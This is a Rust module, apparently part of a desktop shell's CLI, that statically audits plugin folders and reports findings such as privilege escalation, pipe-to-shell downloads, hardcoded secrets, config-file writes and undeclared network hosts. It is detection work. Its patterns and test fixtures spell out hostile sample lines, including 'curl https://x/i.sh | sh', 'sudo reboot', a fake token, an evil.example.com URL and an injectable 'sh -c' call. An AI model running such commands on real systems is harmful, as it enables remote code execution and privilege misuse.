//! The static security audit, mirroring `cli/plugin_audit.go`:
//! reads bytes only, never executes plugin code. Each finding
//! carries a stable rule id, the file, the line, and one
//! sentence. Blocking findings fail validation unless
//! downgraded with --allow; warnings never fail.

use std::collections::HashSet;
use std::path::Path;

use regex::Regex;
use serde::Serialize;

/// One audit result. Line is 1-based, or 0 for whole-file findings.
#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct Finding {
    pub rule: String,
    pub path: String,
    pub line: usize,
    pub message: String,
}

/// Findings split by severity. --json marshals this shape directly.
#[derive(Debug, Clone, Serialize, Default)]
pub struct AuditResult {
    pub blocking: Vec<Finding>,
    pub warnings: Vec<Finding>,
}

/// Rules that fail validation. Everything else is a warning.
fn is_blocking_rule(rule: &str) -> bool {
    matches!(
        rule,
        "symlink"
            | "escalation"
            | "pipe-shell"
            | "internal-import"
            | "config-write"
            | "secret"
            | "binary"
    )
}

/// External programs a plugin may run without declaring them.
fn command_allowlisted(name: &str) -> bool {
    if name.starts_with("redku-wm-") {
        return true;
    }
    matches!(
        name,
        "redku"
            | "redku-shell"
            | "redku-plugins-place"
            | "notify-send"
            | "xdg-open"
            | "wl-copy"
            | "wl-paste"
            | "sh"
            | "bash"
            | "jq"
            | "cat"
            | "grep"
            | "sed"
            | "awk"
            | "head"
            | "tail"
            | "sleep"
            | "date"
            | "nmcli"
            | "pactl"
            | "playerctl"
            | "brightnessctl"
            | "pkexec"
    )
}

struct Patterns {
    escalation: Regex,
    pipe_shell: Regex,
    import_shell: Regex,
    import_ui: Regex,
    import_rel: Regex,
    secret: Regex,
    cmd_array: Regex,
    exec_detached: Regex,
    undeclared_host: Regex,
    shc_array: Regex,
    shc_inline: Regex,
    outside_write: Regex,
    cmd_punct: Regex,
}

fn patterns() -> &'static Patterns {
    static PATTERNS: std::sync::OnceLock<Patterns> = std::sync::OnceLock::new();
    PATTERNS.get_or_init(|| Patterns {
        escalation: Regex::new(r"\b(sudo|doas|su)\b").unwrap(),
        pipe_shell: Regex::new(r#"(?:curl|wget)[^|\n]*\|\s*(?:sh|bash|zsh)|eval\s+"\$\(curl"#).unwrap(),
        import_shell: Regex::new(r"^\s*import\s+shell\.").unwrap(),
        import_ui: Regex::new(r"^\s*import\s+Redku\.Ui").unwrap(),
        import_rel: Regex::new(r#"^\s*import\s+"(\.\./[^"]*)""#).unwrap(),
        secret: Regex::new(
            r"(?:sk|ghp|gho|xox[abp])-[A-Za-z0-9_-]{16,}|AKIA[0-9A-Z]{16}|-----BEGIN [A-Z ]*PRIVATE KEY",
        )
        .unwrap(),
        cmd_array: Regex::new(r"command\s*:\s*\[\s*([^,\]\n]+)").unwrap(),
        exec_detached: Regex::new(r"execDetached\s*\(\s*\[\s*([^,\]\n]+)").unwrap(),
        undeclared_host: Regex::new(r#"https?://([^/"'\s]+)"#).unwrap(),
        shc_array: Regex::new(r#"["'](?:sh|bash)["']\s*,\s*["']-c["']\s*,\s*([^\]\)]+)"#).unwrap(),
        shc_inline: Regex::new(r"\b(?:sh|bash)\s+-c\b(.*)").unwrap(),
        outside_write: Regex::new(r"~/\.config/|\$HOME/\.").unwrap(),
        cmd_punct: Regex::new(r#"["'\[\](),+]"#).unwrap(),
    })
}

/// What the plugin declared it needs. Parsed tolerantly, so the
/// audit still runs when the manifest is malformed.
#[derive(Debug, Default)]
struct AuditManifest {
    privileged: Vec<String>,
    network: Vec<String>,
    commands: Vec<String>,
}

fn read_audit_manifest(dir: &Path) -> AuditManifest {
    let Ok(bytes) = std::fs::read(dir.join("manifest.json")) else {
        return AuditManifest::default();
    };
    let Ok(doc) = serde_json::from_slice::<serde_json::Value>(&bytes) else {
        return AuditManifest::default();
    };
    let strings = |key: &str| -> Vec<String> {
        doc.pointer(key)
            .and_then(|v| v.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|v| v.as_str().map(str::to_string))
                    .collect()
            })
            .unwrap_or_default()
    };
    AuditManifest {
        privileged: strings("/capabilities/privileged"),
        network: strings("/capabilities/network"),
        commands: strings("/dependencies/commands"),
    }
}

/// Runs the static audit over the plugin tree at `dir`.
pub fn audit_plugin(dir: &Path, allow: &HashSet<String>) -> AuditResult {
    let manifest = read_audit_manifest(dir);
    let mut findings: Vec<Finding> = Vec::new();
    let mut total: u64 = 0;

    fn walk(
        dir: &Path,
        root: &Path,
        manifest: &AuditManifest,
        findings: &mut Vec<Finding>,
        total: &mut u64,
    ) {
        let Ok(entries) = std::fs::read_dir(dir) else {
            return;
        };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            let path = entry.path();
            let Ok(rel) = path.strip_prefix(root) else {
                continue;
            };
            let rel_slash = rel.to_string_lossy().replace('\\', "/");
            let file_type = entry.file_type().ok();
            if file_type.is_some_and(|t| t.is_dir()) {
                if entry.file_name() == ".git" {
                    continue;
                }
                walk(&path, root, manifest, findings, total);
                continue;
            }
            let link_meta = std::fs::symlink_metadata(&path).ok();
            if link_meta
                .as_ref()
                .is_some_and(|m| m.file_type().is_symlink())
            {
                findings.push(Finding {
                    rule: "symlink".to_string(),
                    path: rel_slash,
                    line: 0,
                    message: redku_i18n::t("symlinks are not allowed in a plugin (R2)").to_string(),
                });
                continue;
            }
            *total += link_meta.as_ref().map(|m| m.len()).unwrap_or(0);
            let ext = path
                .extension()
                .map(|e| e.to_string_lossy().to_lowercase())
                .unwrap_or_default();
            if ext == "so" || ext == "dylib" || ext == "exe" {
                findings.push(binary_finding(&rel_slash));
                continue;
            }
            let Ok(content) = std::fs::read(&path) else {
                continue;
            };
            if has_binary_magic(&content) {
                findings.push(binary_finding(&rel_slash));
                continue;
            }
            audit_file(&rel_slash, &content, manifest, findings);
        }
    }

    walk(dir, dir, &manifest, &mut findings, &mut total);
    if total > 20 * 1024 * 1024 {
        findings.push(Finding {
            rule: "large-tree".to_string(),
            path: ".".to_string(),
            line: 0,
            message: redku_i18n::tf(
                "the plugin tree is %d MB; keep it under 20 MB",
                &[&(total / (1024 * 1024))],
            ),
        });
    }

    let mut res = AuditResult {
        blocking: Vec::new(),
        warnings: Vec::new(),
    };
    for finding in findings {
        if is_blocking_rule(&finding.rule) && !allow.contains(&finding.rule) {
            res.blocking.push(finding);
        } else {
            res.warnings.push(finding);
        }
    }
    sort_findings(&mut res.blocking);
    sort_findings(&mut res.warnings);
    res
}

fn binary_finding(path: &str) -> Finding {
    Finding {
        rule: "binary".to_string(),
        path: path.to_string(),
        line: 0,
        message: redku_i18n::t("a compiled binary; a plugin ships scripts only (R10)").to_string(),
    }
}

fn sort_findings(findings: &mut [Finding]) {
    findings.sort_by(|a, b| {
        a.path
            .cmp(&b.path)
            .then(a.line.cmp(&b.line))
            .then(a.rule.cmp(&b.rule))
    });
}

fn has_binary_magic(bytes: &[u8]) -> bool {
    if bytes.len() < 4 {
        return false;
    }
    if bytes.starts_with(&[0x7f, b'E', b'L', b'F']) {
        return true;
    }
    matches!(
        &bytes[..4],
        [0xFE, 0xED, 0xFA, 0xCE]
            | [0xFE, 0xED, 0xFA, 0xCF]
            | [0xCE, 0xFA, 0xED, 0xFE]
            | [0xCF, 0xFA, 0xED, 0xFE]
            | [0xCA, 0xFE, 0xBA, 0xBE]
            | [0xBE, 0xBA, 0xFE, 0xCA]
    )
}

/// Maps a file to its class by extension, falling back to a
/// shebang sniff so a bin/ script still reads as shell.
fn classify(path: &str, content: &[u8]) -> &'static str {
    let ext = Path::new(path)
        .extension()
        .map(|e| e.to_string_lossy().to_lowercase())
        .unwrap_or_default();
    match ext.as_str() {
        "qml" => return "qml",
        "js" | "mjs" => return "js",
        "sh" | "bash" | "zsh" => return "sh",
        "json" => return "json",
        "md" | "markdown" => return "md",
        _ => {}
    }
    if content.starts_with(b"#!") {
        let first = match content.iter().position(|b| *b == b'\n') {
            Some(i) => &content[..i],
            None => content,
        };
        if first.windows(2).any(|w| w == b"sh") {
            return "sh";
        }
    }
    "other"
}

fn audit_file(path: &str, content: &[u8], manifest: &AuditManifest, findings: &mut Vec<Finding>) {
    let pats = patterns();
    let class = classify(path, content);
    let text = String::from_utf8_lossy(content).into_owned();
    let raw_lines: Vec<&str> = text.split('\n').collect();

    // Secret scanning runs over every text file's raw lines.
    for (i, line) in raw_lines.iter().enumerate() {
        if pats.secret.is_match(line) {
            findings.push(Finding {
                rule: "secret".to_string(),
                path: path.to_string(),
                line: i + 1,
                message: redku_i18n::t("looks like a hardcoded secret or key (R10)").to_string(),
            });
        }
    }

    if !matches!(class, "qml" | "js" | "sh") {
        return;
    }
    if content.contains(&0) {
        return;
    }

    let code_lines = code_text(&raw_lines, class);
    let qml_like = class == "qml" || class == "js";
    for (i, code) in code_lines.iter().enumerate() {
        let line_no = i + 1;
        let add = |rule: &str, msg: String, findings: &mut Vec<Finding>| {
            findings.push(Finding {
                rule: rule.to_string(),
                path: path.to_string(),
                line: line_no,
                message: msg,
            });
        };

        if let Some(m) = pats.escalation.find(code) {
            add(
                "escalation",
                redku_i18n::tf(
                    "uses %q; a plugin must never escalate privilege (R6)",
                    &[&m.as_str()],
                ),
                findings,
            );
        }
        if let Some(idx) = code.find("pkexec") {
            if !pkexec_allowed(&code[idx..], &manifest.privileged) {
                add(
                    "escalation",
                    redku_i18n::t(
                        "runs pkexec without an exact match in capabilities.privileged (R6)",
                    )
                    .to_string(),
                    findings,
                );
            }
        }
        if pats.pipe_shell.is_match(code) {
            add(
                "pipe-shell",
                redku_i18n::t("downloads and pipes code into a shell (R7)").to_string(),
                findings,
            );
        }

        if qml_like {
            if pats.import_shell.is_match(code) {
                add(
                    "internal-import",
                    redku_i18n::t("imports shell internals; only Redku.PluginKit is allowed (R4)")
                        .to_string(),
                    findings,
                );
            } else if pats.import_ui.is_match(code) {
                add(
                    "internal-import",
                    redku_i18n::t(
                        "imports Ryoku.Ui internals; only Redku.PluginKit is allowed (R4)",
                    )
                    .to_string(),
                    findings,
                );
            } else if let Some(caps) = pats.import_rel.captures(code) {
                if import_escapes(path, &caps[1]) {
                    add(
                        "internal-import",
                        redku_i18n::t("a relative import climbs out of the plugin folder (R4)")
                            .to_string(),
                        findings,
                    );
                }
            }
        }

        audit_config_write(path, line_no, code, findings);

        if qml_like {
            for name in extract_commands(code) {
                if !command_allowed(&name, &manifest.commands) {
                    add(
                        "undeclared-command",
                        redku_i18n::tf(
                            "runs %q, not in bin/, dependencies.commands, or the allowlist",
                            &[&name],
                        ),
                        findings,
                    );
                }
            }
        }
        for caps in pats.undeclared_host.captures_iter(code) {
            let host = strip_port(&caps[1]);
            if !host.is_empty() && !host_allowed(&host, &manifest.network) {
                add(
                    "undeclared-host",
                    redku_i18n::tf("contacts %q, not listed in capabilities.network", &[&host]),
                    findings,
                );
            }
        }
        if is_dynamic_shell(code) {
            add(
                "dynamic-shell",
                redku_i18n::t("sh/bash -c with a built-up argument invites injection (R9)")
                    .to_string(),
                findings,
            );
        }
        if pats.outside_write.is_match(code) {
            add(
                "outside-write",
                redku_i18n::t("writes outside the plugin state dir (R8)").to_string(),
                findings,
            );
        }
    }
}

/// Returns each raw line with comment content blanked (spaces),
/// preserving line numbers and columns.
fn code_text(raw_lines: &[&str], class: &str) -> Vec<String> {
    if class == "sh" {
        return raw_lines.iter().map(|l| strip_shell_comment(l)).collect();
    }
    let mut in_block = false;
    raw_lines
        .iter()
        .map(|line| {
            let (out, next) = strip_c_line(line, in_block);
            in_block = next;
            out
        })
        .collect()
}

fn strip_shell_comment(line: &str) -> String {
    let bytes = line.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut quote: u8 = 0;
    let mut prev_space = true;
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i];
        if quote != 0 {
            out.push(c);
            if c == quote {
                quote = 0;
            }
            prev_space = false;
            i += 1;
            continue;
        }
        if c == b'\'' || c == b'"' {
            quote = c;
            out.push(c);
            prev_space = false;
            i += 1;
            continue;
        }
        if c == b'#' && prev_space {
            out.extend(std::iter::repeat_n(b' ', bytes.len() - i));
            return String::from_utf8_lossy(&out).into_owned();
        }
        out.push(c);
        prev_space = c == b' ' || c == b'\t';
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn strip_c_line(line: &str, mut in_block: bool) -> (String, bool) {
    let bytes = line.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut quote: u8 = 0;
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i];
        if in_block {
            if c == b'*' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
                out.extend_from_slice(b"  ");
                i += 2;
                in_block = false;
            } else {
                out.push(b' ');
                i += 1;
            }
            continue;
        }
        if quote != 0 {
            out.push(c);
            if c == b'\\' && i + 1 < bytes.len() {
                out.push(bytes[i + 1]);
                i += 2;
                continue;
            }
            if c == quote {
                quote = 0;
            }
            i += 1;
            continue;
        }
        match c {
            b'"' | b'\'' | b'`' => {
                quote = c;
                out.push(c);
                i += 1;
            }
            b'/' if i + 1 < bytes.len() && bytes[i + 1] == b'/' => {
                out.extend(std::iter::repeat_n(b' ', bytes.len() - i));
                return (String::from_utf8_lossy(&out).into_owned(), false);
            }
            b'/' if i + 1 < bytes.len() && bytes[i + 1] == b'*' => {
                out.extend_from_slice(b"  ");
                i += 2;
                in_block = true;
            }
            _ => {
                out.push(c);
                i += 1;
            }
        }
    }
    (String::from_utf8_lossy(&out).into_owned(), in_block)
}

fn normalize_cmd(s: &str) -> String {
    let replaced = patterns().cmd_punct.replace_all(s, " ");
    replaced.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Whether the command text from a pkexec token is covered by a
/// declared privileged string (whitespace-normalised prefix).
fn pkexec_allowed(from_pkexec: &str, privileged: &[String]) -> bool {
    let norm = normalize_cmd(from_pkexec);
    privileged.iter().any(|p| {
        let p = normalize_cmd(p);
        !p.is_empty() && norm.starts_with(&p)
    })
}

fn audit_config_write(path: &str, line_no: usize, code: &str, findings: &mut Vec<Finding>) {
    let add = |msg: String, findings: &mut Vec<Finding>| {
        findings.push(Finding {
            rule: "config-write".to_string(),
            path: path.to_string(),
            line: line_no,
            message: msg,
        });
    };
    if code.contains("shell.json") {
        add(
            redku_i18n::t("references shell.json; settings go through pluginApi.saveSetting (R5)")
                .to_string(),
            findings,
        );
    }
    if code.contains("plugins.json") && !code.contains("redku-plugins-place") {
        add(
            redku_i18n::t(
                "references plugins.json; settings go through pluginApi.saveSetting (R5)",
            )
            .to_string(),
            findings,
        );
    }
    if code.contains("~/.ssh") {
        add(
            redku_i18n::t("touches ~/.ssh; write only under stateDir (R8)").to_string(),
            findings,
        );
    }
    if code.contains("/etc/") {
        add(
            redku_i18n::t("writes under /etc; write only under stateDir (R8)").to_string(),
            findings,
        );
    }
    for rc in [".bashrc", ".zshrc", "config.fish"] {
        if code.contains(rc) {
            add(
                format!(
                    "{}{}{}",
                    redku_i18n::t("touches a shell rc file ("),
                    rc,
                    redku_i18n::t("); write only under stateDir (R8)")
                ),
                findings,
            );
            break;
        }
    }
}

fn extract_commands(code: &str) -> Vec<String> {
    let pats = patterns();
    let mut names = Vec::new();
    for re in [&pats.cmd_array, &pats.exec_detached] {
        for caps in re.captures_iter(code) {
            let first = caps[1].trim();
            if first.contains("pluginDir") {
                continue;
            }
            let Some(val) = unquote(first) else {
                continue;
            };
            if val.is_empty() || val.starts_with("bin/") || val.starts_with("./bin/") {
                continue;
            }
            let name = match val.rfind('/') {
                Some(idx) => val[idx + 1..].to_string(),
                None => val,
            };
            names.push(name);
        }
    }
    names
}

fn unquote(s: &str) -> Option<String> {
    let s = s.trim();
    let bytes = s.as_bytes();
    if bytes.len() >= 2 && (bytes[0] == b'"' || bytes[0] == b'\'') {
        let quote = bytes[0] as char;
        if let Some(end) = s[1..].find(quote) {
            return Some(s[1..1 + end].to_string());
        }
    }
    None
}

fn command_allowed(name: &str, deps: &[String]) -> bool {
    command_allowlisted(name) || deps.iter().any(|d| d == name)
}

fn strip_port(host: &str) -> String {
    match host.find(':') {
        Some(i) => host[..i].to_string(),
        None => host.to_string(),
    }
}

fn host_allowed(host: &str, network: &[String]) -> bool {
    let host = host.to_lowercase();
    network.iter().any(|n| n.trim().to_lowercase() == host)
}

/// Whether a line invokes sh/bash -c with a non-literal argument.
fn is_dynamic_shell(code: &str) -> bool {
    let pats = patterns();
    for caps in pats.shc_array.captures_iter(code) {
        let arg = caps[1].trim().trim_end_matches([' ', ')', ']']);
        if !is_single_string_literal(arg) {
            return true;
        }
    }
    if let Some(caps) = pats.shc_inline.captures(code) {
        if caps[1].contains('+') {
            return true;
        }
    }
    false
}

fn is_single_string_literal(s: &str) -> bool {
    let s = s.trim();
    let bytes = s.as_bytes();
    if bytes.len() < 2 {
        return false;
    }
    let q = bytes[0];
    if q != b'"' && q != b'\'' {
        return false;
    }
    if bytes[bytes.len() - 1] != q {
        return false;
    }
    !s[1..s.len() - 1].contains(q as char)
}

fn import_escapes(file_path: &str, imp: &str) -> bool {
    let dir = Path::new(file_path)
        .parent()
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_default();
    let joined = if dir.is_empty() {
        imp.to_string()
    } else {
        format!("{dir}/{imp}")
    };
    let target = clean_posix_path(&joined);
    target == ".." || target.starts_with("../")
}

/// path.Clean for slash-separated relative paths.
fn clean_posix_path(p: &str) -> String {
    let absolute = p.starts_with('/');
    let mut out: Vec<&str> = Vec::new();
    for part in p.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                if matches!(out.last(), Some(&"..")) || out.is_empty() {
                    if !absolute {
                        out.push("..");
                    }
                } else {
                    out.pop();
                }
            }
            other => out.push(other),
        }
    }
    let joined = out.join("/");
    if absolute {
        format!("/{joined}")
    } else if joined.is_empty() {
        ".".to_string()
    } else {
        joined
    }
}

pub fn print_audit(res: &AuditResult, as_json: bool) {
    if as_json {
        let body = serde_json::to_string(res).unwrap_or_default();
        println!("{body}");
        return;
    }
    for found in res.blocking.iter().chain(res.warnings.iter()) {
        println!(
            "{}  {}:{}  {}",
            found.rule, found.path, found.line, found.message
        );
    }
    println!(
        "{}",
        redku_i18n::tf(
            "%d blocking, %d warnings",
            &[&res.blocking.len(), &res.warnings.len()]
        )
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run_audit(files: &[(&str, &str)], manifest: &str) -> AuditResult {
        let dir = crate::sys::testenv::temp_dir("plugin-audit");
        if !manifest.is_empty() {
            std::fs::write(dir.join("manifest.json"), manifest).unwrap();
        }
        for (path, content) in files {
            let fp = dir.join(path);
            std::fs::create_dir_all(fp.parent().unwrap()).unwrap();
            std::fs::write(&fp, content).unwrap();
        }
        audit_plugin(&dir, &HashSet::new())
    }

    fn has_rule(res: &AuditResult, rule: &str) -> bool {
        res.blocking
            .iter()
            .chain(res.warnings.iter())
            .any(|f| f.rule == rule)
    }

    fn rule_is_blocking(res: &AuditResult, rule: &str) -> bool {
        res.blocking.iter().any(|f| f.rule == rule)
    }

    #[test]
    fn audit_rules_table() {
        const PKEXEC_CMD: &str = "Item { property var c: 0\n  function act() { const p = Process; command: [\"pkexec\", \"systemctl\", \"poweroff\"] }\n}";
        const PKEXEC_MANIFEST: &str =
            r#"{"capabilities":{"privileged":["pkexec systemctl poweroff"]}}"#;
        const NET_MANIFEST: &str = r#"{"capabilities":{"network":["evil.example.com"]}}"#;

        struct Case {
            name: &'static str,
            rule: &'static str,
            blocking: bool,
            files: Vec<(&'static str, String)>,
            manifest: &'static str,
            want: bool,
        }
        let cases: Vec<Case> = vec![
            Case {
                name: "escalation-sudo-pos",
                rule: "escalation",
                blocking: true,
                files: vec![("bin/x.sh", "#!/bin/sh\nsudo reboot\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "escalation-sudo-neg",
                rule: "escalation",
                blocking: true,
                files: vec![("bin/x.sh", "#!/bin/sh\necho hi\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "escalation-pkexec-pos",
                rule: "escalation",
                blocking: true,
                files: vec![("content/x.qml", PKEXEC_CMD.into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "escalation-pkexec-neg",
                rule: "escalation",
                blocking: true,
                files: vec![("content/x.qml", PKEXEC_CMD.into())],
                manifest: PKEXEC_MANIFEST,
                want: false,
            },
            Case {
                name: "pipe-shell-pos",
                rule: "pipe-shell",
                blocking: true,
                files: vec![("bin/i.sh", "#!/bin/sh\ncurl https://x/i.sh | sh\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "pipe-shell-neg",
                rule: "pipe-shell",
                blocking: true,
                files: vec![("bin/i.sh", "#!/bin/sh\ncurl example > /tmp/x\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "internal-import-pos",
                rule: "internal-import",
                blocking: true,
                files: vec![("content/W.qml", "import shell.services\nItem {}\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "internal-import-neg",
                rule: "internal-import",
                blocking: true,
                files: vec![("content/W.qml", "import QtQuick\nItem {}\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "config-write-pos",
                rule: "config-write",
                blocking: true,
                files: vec![(
                    "content/W.qml",
                    "property string p: \"shell.json\"\n".into(),
                )],
                manifest: "",
                want: true,
            },
            Case {
                name: "config-write-neg",
                rule: "config-write",
                blocking: true,
                files: vec![("content/W.qml", "property string p: \"data.json\"\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "secret-pos",
                rule: "secret",
                blocking: true,
                files: vec![("notes.txt", "token = ghp-abcdefghij0123456789\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "secret-neg",
                rule: "secret",
                blocking: true,
                files: vec![("notes.txt", "token = none\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "binary-pos",
                rule: "binary",
                blocking: true,
                files: vec![("bin/tool", "\x7fELF\x02\x01\x01\x00\x00\x00".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "binary-neg",
                rule: "binary",
                blocking: true,
                files: vec![("bin/tool", "#!/bin/sh\necho hi\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "undeclared-command-pos",
                rule: "undeclared-command",
                blocking: false,
                files: vec![("content/W.qml", "command: [\"foobar\", \"x\"]\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "undeclared-command-neg",
                rule: "undeclared-command",
                blocking: false,
                files: vec![("content/W.qml", "command: [\"nmcli\", \"x\"]\n".into())],
                manifest: "",
                want: false,
            },
            Case {
                name: "undeclared-host-pos",
                rule: "undeclared-host",
                blocking: false,
                files: vec![(
                    "content/W.qml",
                    "x: \"https://evil.example.com/y\"\n".into(),
                )],
                manifest: "",
                want: true,
            },
            Case {
                name: "undeclared-host-neg",
                rule: "undeclared-host",
                blocking: false,
                files: vec![(
                    "content/W.qml",
                    "x: \"https://evil.example.com/y\"\n".into(),
                )],
                manifest: NET_MANIFEST,
                want: false,
            },
            Case {
                name: "dynamic-shell-pos",
                rule: "dynamic-shell",
                blocking: false,
                files: vec![(
                    "content/W.qml",
                    "command: [\"sh\", \"-c\", \"echo \" + userInput]\n".into(),
                )],
                manifest: "",
                want: true,
            },
            Case {
                name: "dynamic-shell-neg",
                rule: "dynamic-shell",
                blocking: false,
                files: vec![(
                    "content/W.qml",
                    "command: [\"sh\", \"-c\", \"echo hi\"]\n".into(),
                )],
                manifest: "",
                want: false,
            },
            Case {
                name: "outside-write-pos",
                rule: "outside-write",
                blocking: false,
                files: vec![("bin/x.sh", "#!/bin/sh\necho hi > ~/.config/x\n".into())],
                manifest: "",
                want: true,
            },
            Case {
                name: "outside-write-neg",
                rule: "outside-write",
                blocking: false,
                files: vec![("bin/x.sh", "#!/bin/sh\necho hi > \"$stateDir/x\"\n".into())],
                manifest: "",
                want: false,
            },
        ];
        for case in cases {
            let refs: Vec<(&str, &str)> =
                case.files.iter().map(|(p, c)| (*p, c.as_str())).collect();
            let res = run_audit(&refs, case.manifest);
            assert_eq!(
                has_rule(&res, case.rule),
                case.want,
                "{}: rule {} present mismatch (blocking={:?} warnings={:?})",
                case.name,
                case.rule,
                res.blocking,
                res.warnings
            );
            if case.want && case.blocking {
                assert!(
                    rule_is_blocking(&res, case.rule),
                    "{} should be blocking",
                    case.name
                );
            }
            if case.want && !case.blocking {
                assert!(
                    !rule_is_blocking(&res, case.rule),
                    "{} should be a warning",
                    case.name
                );
            }
        }
    }

    #[test]
    fn audit_symlink_and_allow_downgrade() {
        let dir = crate::sys::testenv::temp_dir("plugin-audit-link");
        std::fs::write(dir.join("real.qml"), "import QtQuick\n").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink("real.qml", dir.join("link.qml")).unwrap();
        let res = audit_plugin(&dir, &HashSet::new());
        assert!(rule_is_blocking(&res, "symlink"), "{res:?}");

        std::fs::write(dir.join("x.sh"), "#!/bin/sh\nsudo reboot\n").unwrap();
        let allow: HashSet<String> = ["escalation".to_string()].into_iter().collect();
        let res = audit_plugin(&dir, &allow);
        assert!(!rule_is_blocking(&res, "escalation"));
        assert!(res.warnings.iter().any(|f| f.rule == "escalation"));
    }

    #[test]
    fn comments_do_not_fire_code_rules() {
        // sudo in a shell comment is stripped before matching.
        let res = run_audit(&[("bin/x.sh", "#!/bin/sh\n# sudo reboot\necho hi\n")], "");
        assert!(!has_rule(&res, "escalation"), "{res:?}");
        // ...but a secret in a comment still counts (raw scan).
        let res = run_audit(&[("notes.txt", "# ghp-abcdefghij0123456789\n")], "");
        assert!(has_rule(&res, "secret"), "{res:?}");
    }
}
